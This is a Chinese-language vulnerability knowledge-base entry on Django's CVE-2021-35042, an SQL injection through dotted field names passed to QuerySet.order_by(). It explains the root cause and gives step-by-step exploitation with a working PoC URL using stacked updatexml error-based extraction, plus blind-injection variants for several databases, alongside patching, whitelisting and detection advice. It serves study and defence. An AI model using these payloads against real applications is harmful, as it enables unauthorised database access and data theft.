---
id: web-python-framework-django-orderby-dot-column-sqli
title: Django order_by 带点列名 SQL 注入（CVE-2021-35042）：add_ordering 遇点号跳过校验，RawSQL 只包裹表名不处理列名
type: scenario
domain: web
path: web/python/framework
technique: django-orderby-dotted-column-rawsql-sqli
aliases:
- CVE-2021-35042
- Django order_by SQL注入
- order_by 带点字段注入
- get_order_by RawSQL 注入
- 列名校验绕过
- Django ORDER BY 注入
tags:
- django
- python
- sqli
- orm
- order_by
- rawsql
- mysql
- cve-2021-35042
cve:
- CVE-2021-35042
affected_versions: Django 3.1.x < 3.1.13、3.2.x < 3.2.5（原文/NVD 明确标注）
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V822
  verified_at: '2026-11-15T15:43:33+08:00'
  notes: 已对照原文核对 CVE-2021-35042 版本区间（3.1.x<3.1.13、3.2.x<3.2.5）与 NVD 截图一致；add_ordering 点号跳过校验、get_order_by RawSQL 拼接、updatexml 堆叠 PoC 与报错回显均与原文一致
---

## 一句话结论

Django 受影响版本中，`QuerySet.order_by()` 收到含点号 `.` 的字段名时会走“带表列名”分支：`add_ordering()` 直接 `continue` 跳过了 `names_to_path()` 的列名校验；后续 `SQLCompiler.get_order_by()` 用 `RawSQL('%s.%s' % (quote_name_unless_alias(table), col))` 拼接排序表达式，表名被引号包裹并核对别名表，但点号后的列名原样进入 SQL。应用若把用户输入直接传给 `order_by()`（CVE-2021-35042），用 `)` 闭合外层括号加注释符即可注入任意 SQL。

## 原理

- **入口**：`order_by(*field_names)` 先 `clear_ordering()` 再 `add_ordering(*field_names)`。`add_ordering()` 对每个字符串做五次判断：含 `.`、等于 `?`、以 `-` 开头、在 `annotations` 中、在 `extra` 中；命中 `.` 分支时只发 `RemovedInDjango40Warning` 警告后 `continue`，**不会**执行后面的 `self.names_to_path(item.split(LOOKUP_SEP), self.model._meta)` 列名合法性检查。
- **SQL 编译**：`SQLCompiler.get_order_by()` 中，字段含 `.` 时按第一个点拆成 `table, col`，然后 `RawSQL('%s.%s' % (self.quote_name_unless_alias(table), col), [])`。`RawSQL` 不经过参数绑定，整段作为原生 SQL 片段进入 `ORDER BY`；`quote_name_unless_alias` 只对 table 部分做别名表核对与引号包裹，`col` 部分没有任何过滤或转义。
- **可注入性**：ORM 生成排序时会包一层括号，如 `ORDER BY (app_user.name) ASC LIMIT 21`。用户把 `order_by` 设为 `vuln_app_user.name);select ... --`，`col` 原样拼进去后用 `)` 闭合括号，再用 `#`/`--` 注释掉尾部的 `) ASC LIMIT 21`，注入语句即成为合法 SQL。
- **为什么表名位置没被利用**：table 部分会被 `quote_name_unless_alias` 处理，只有命中真实表/别名时才能以原样输出，否则会被当成普通标识符引号包裹导致后续解析失败；所以 payload 里 table 要填目标的真实表名（原文为 `vuln_app_user`）。
- **修复**：3.1.13/3.2.5 中该分支不再直接 `continue` 跳过校验，带点字段同样要经过 `names_to_path()` 验证；Django 4.0 移除了通过 `order_by` 直接传“原生列名”的兼容能力。

## 触发条件

- Django 版本在受影响区间（3.1.x < 3.1.13、3.2.x < 3.2.5）。
- 应用把客户端可控字符串直接传给 `QuerySet.order_by()`，例如 `res = User.objects.order_by(request.GET.get('order_by', 'vuln'))`；对排序字段使用枚举白名单的代码不受影响。
- 知道目标模型的真实表名（或可用别名），用于通过表名位置的处理。
- 数据库/驱动支持所用注入语法：原文 MySQL 环境用堆叠的 `updatexml` 报错回显；单语句场景可改用子查询、布尔或时间盲注。

## 利用步骤

1. 找接受排序参数并直接传入 `order_by()` 的接口（版本在受影响区间）。
2. 发送正常值（如 `vuln`）确认可用；调试页/日志中确认生成的 `ORDER BY "app_user"."vuln" ASC`。
3. 发送 `order_by=vuln_app_user.name)` 观察 SQL 变为 `ORDER BY (`app_user`.name) ASC ...`，并确认带点字段没有报 `FieldError`（说明跳过了列名校验）。
4. 补上注释与注入语句：`order_by=vuln_app_user.name);select updatexml(1, concat(0x7e,(select @@version)),1)#`，让 `)` 闭合外层括号、`#` 注释掉模板尾部 `) ASC LIMIT 21`。
5. 观察数据库报错（原文 MySQL 返回 `XPATH syntax error: '~5.7.26'`，版本号回显），确认堆叠语句执行；随后替换 `updatexml` 内的子查询读取业务数据。
6. 若目标不支持堆叠或多语句，改为构造单语句表达式：如 `order_by=<table>.id,(select ...)`、时间盲注函数等，按数据库调整。

## PoC

漏洞视图核心：

```python
def vuln(request):
    query = request.GET.get('order_by', default='vuln')
    res = User.objects.order_by(query)
    return HttpResponse(res.values())
```

正常请求生成 SQL：

```sql
SELECT "app_user"."vuln", "app_user"."order_by" FROM "app_user"
ORDER BY "app_user"."order_by" ASC, "app_user"."vuln" ASC
```

参数 `app_user.name) --` 时生成：

```sql
SELECT `app_user`.`id`, `app_user`.`name` FROM `app_user`
ORDER BY (`app_user`.name) --) ASC LIMIT 21
```

原文利用 URL（MySQL 报错回显）：

```text
http://127.0.0.1:8000/vuln/?order_by=vuln_app_user.name);select%20updatexml(1,%20concat(0x7e,(select%20@@version)),1)%23
```

返回数据库报错：

```text
(1105, "XPATH syntax error: '~5.7.26'")
```

## 变体与关联

- 变体（数据库）：MySQL 用 `updatexml`/`extractvalue` 报错或 `SLEEP()` 时间盲注；PostgreSQL 用 `pg_sleep()`、子查询或 `cast(... as numeric)` 报错；SQLite 用 `CASE WHEN` 布尔盲注。堆叠注入需驱动/连接开启多语句支持。
- 变体（注入位置）：同一 `RawSQL` 拼接分支在后续版本继续演化；[[web-generic-sqli-django-orderby-filteredrelation-period-alias]]（CVE-2026-1312）是本 CVE 修复多年后借助 `FilteredRelation` 别名重新把带点字段送进同一 RawSQL 分支的绕过，触发条件与版本完全不同。
- 关联：[[web-python-framework-django-annotate-kwargs-alias-sqli]]（CVE-2022-28346，列别名位置的注入）；[[web-python-framework-django-cve-2022-34265-extract-trunc-sqli]]（lookup_name/kind 直拼）；[[web-generic-sqli-django-filteredrelation-alias]]（CVE-2025-57833，JOIN 别名注入）。
- 边界：`order_by` 只接受固定枚举/模型字段时不成立；带点字段在修复版本会经 `names_to_path` 校验并抛 `FieldError`；Django 4.0 起该“原生列名”写法被移除。

## 检测与防御

- 修复：升级 Django 至 3.1.13、3.2.5 或更高版本。
- 防御：`order_by` 只允许预定义字段白名单（不要透传请求参数）；需要动态排序时做映射表（`{'name': 'name', 'date': 'created_at'}`）；对含 `.`、`)`、`,`、`#`、`--`、空白的排序参数拒绝。
- 检测：请求参数出现 `order_by=` 且值含点号、括号、注释符、`updatexml`/`sleep`/`pg_sleep` 等；SQL 日志出现 `ORDER BY (<table>.<col>);`、`ORDER BY (` 后跟异常表达式；数据库报 `XPATH syntax error`、`syntax error` 等错误。
- 加固：数据库账号最小权限；Django 调试页只在内网开启；ORM 生成的 SQL 纳入审计。
